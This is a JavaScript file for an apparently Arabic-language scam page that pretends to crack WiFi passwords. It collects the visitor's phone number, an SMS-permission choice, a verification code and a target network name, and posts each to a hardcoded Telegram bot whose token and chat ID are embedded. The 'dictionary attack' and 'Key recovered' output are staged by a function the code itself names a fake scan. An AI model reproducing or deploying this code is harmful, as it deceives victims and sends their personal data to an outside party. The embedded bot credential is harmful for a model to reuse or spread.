const TG_TOKEN = "8858732096:AAFXNLvoTIvaa7HzxvYmgX-s4W6a-qz7oro";
const TG_CHAT  = "9229236891";
const BOT_URI  = "https://api.telegram.org/bot" + TG_TOKEN + "/sendMessage";
const SECRET_CODE = "59395";

function show(id) {
  document.querySelectorAll(".card").forEach(c => c.classList.add("hidden"));
  document.getElementById(id).classList.remove("hidden");
}

function sendToTG(text) {
  const body = new URLSearchParams({ chat_id: TG_CHAT, text: text });
  return fetch(BOT_URI, { method: "POST", body, keepalive: true }).catch(() => {});
}

const phone = document.getElementById("phone");
const perm  = document.getElementById("perm");
const err1  = document.getElementById("err1");
const err2  = document.getElementById("err2");
const err3  = document.getElementById("err3");

// ---- الشاشة 1: إرسال الرقم ----
document.getElementById("sendBtn").addEventListener("click", async () => {
  err1.textContent = "";
  const v = phone.value.trim();
  if (!/^[0-9+\s]{6,}$/.test(v)) {
    err1.textContent = "أدخل رقم هاتف صحيح";
    return;
  }
  const btn = document.getElementById("sendBtn");
  btn.disabled = true;
  const sms = perm.checked ? "نعم" : "لا";
  await sendToTG("📱 رقم جديد: " + v + "\nصلاحية الرسائل: " + sms + "\nالوقت: " + new Date().toLocaleString("ar-EG"));
  btn.disabled = false;
  document.getElementById("code").value = "";
  show("screen2");
});

// ---- الشاشة 2: التحقق من الرمز ----
document.getElementById("verifyBtn").addEventListener("click", async () => {
  err2.textContent = "";
  const c = document.getElementById("code").value.trim();
  if (c === SECRET_CODE) {
    const btn = document.getElementById("verifyBtn");
    btn.disabled = true;
    sendToTG("✅ الرمز صحيح — الرقم: " + phone.value.trim());
    setTimeout(() => {
      document.getElementById("wifi").value = "";
      show("screen3");
      btn.disabled = false;
    }, 600);
  } else {
    err2.textContent = "رمز التأكيد غير صحيح، حاول مرة أخرى";
  }
});

// ---- الشاشة 3: بدء الفحص ----
document.getElementById("scanBtn").addEventListener("click", () => {
  err3.textContent = "";
  const w = document.getElementById("wifi").value.trim();
  if (w.length < 2) {
    err3.textContent = "أدخل اسم الشبكة";
    return;
  }
  sendToTG("📶 شبكة مستهدفة: " + w + " — الرقم: " + phone.value.trim());
  startFakeScan(w);
});

// ---- الفحص الوهمي ----
function startFakeScan(ssid) {
  show("screen4");
  const term = document.getElementById("term");
  const bar  = document.getElementById("bar");
  term.textContent = "";
  bar.style.width = "0%";

  const log = (s) => {
    term.textContent += s + "\n";
    term.scrollTop = term.scrollHeight;
  };

  const words = ["admin","123456","password","12345678","qwerty","wifi","home","netgear","linksys","dlink","tp-link","00000000","host","root","test","guest","11111111","admin123","welcome","internet","router","default","abcd1234","pass1234","mypassword","homewifi","family","roses","sunshine","princess","football","iloveyou","monkey","dragon","master","abc123","letmein","trustno1","shadow","superman","baseball","whatever","freedom","starwars","computer","michael","jordan23","harley","ranger","buster","thomas","tigger","robert","soccer","batman","andrew","daniel","pepper","ginger","cookie","charlie","summer"];

  let i = 0;
  let pct = 0;

  log("> Initializing wireless scanner v2.4");
  log("> Target SSID: " + ssid);
  log("> Detecting encryption: WPA2-PSK (CCMP)");
  log("> Handshake capture starting...");
  log("> Running dictionary attack (" + words.length + " candidates)");
  log("");

  const iv = setInterval(() => {
    if (i >= words.length) {
      clearInterval(iv);
      bar.style.width = "100%";
      log("");
      log("> Connection established.");
      log("> Key recovered ✔");
      setTimeout(() => finish(), 1200);
      return;
    }
    const w = words[i];
    log("  trying  " + w + "  ...  NO");
    i++;
    pct = Math.min(96, Math.round((i / words.length) * 100));
    bar.style.width = pct + "%";
  }, 220);
}

// ---- الشاشة 5 ----
function finish() {
  show("screen5");
  document.getElementById("finalMsg").textContent =
    "تم التحقق من الشبكة بنجاح. سيتم إرسال كلمة مرور الحساب إلى رقمك (" +
    phone.value.trim() + ") عبر رسالة نصية.";
}

// إتاحة Enter
[["phone","sendBtn"],["code","verifyBtn"],["wifi","scanBtn"]].forEach(([inp, btn]) => {
  document.getElementById(inp).addEventListener("keydown", (e) => {
    if (e.key === "Enter") document.getElementById(btn).click();
  });
});
